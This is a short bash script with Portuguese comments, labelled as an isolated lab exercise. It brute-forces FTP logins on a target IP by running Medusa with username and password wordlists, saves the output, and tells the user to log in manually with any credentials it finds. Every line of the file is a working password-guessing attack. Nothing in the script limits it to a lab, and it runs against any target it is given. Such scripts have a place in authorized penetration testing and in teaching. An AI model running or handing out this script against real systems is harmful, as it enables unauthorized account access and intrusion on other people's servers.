#!/usr/bin/env bash
# Forca bruta FTP com Medusa - laboratorio isolado
# Uso: ./02_ftp_bruteforce.sh <IP-alvo>

set -euo pipefail
TARGET="${1:?Uso: $0 <IP-alvo>}"

mkdir -p resultados
medusa -h "$TARGET" \
  -U ../wordlists/usuarios.txt \
  -P ../wordlists/senhas.txt \
  -M ftp \
  -t 4 \
  | tee "resultados/ftp-bruteforce.txt"

echo
echo "[*] Saida salva em resultados/ftp-bruteforce.txt"
echo "[*] Para validar manualmente: ftp $TARGET  (use as credenciais encontradas acima)"
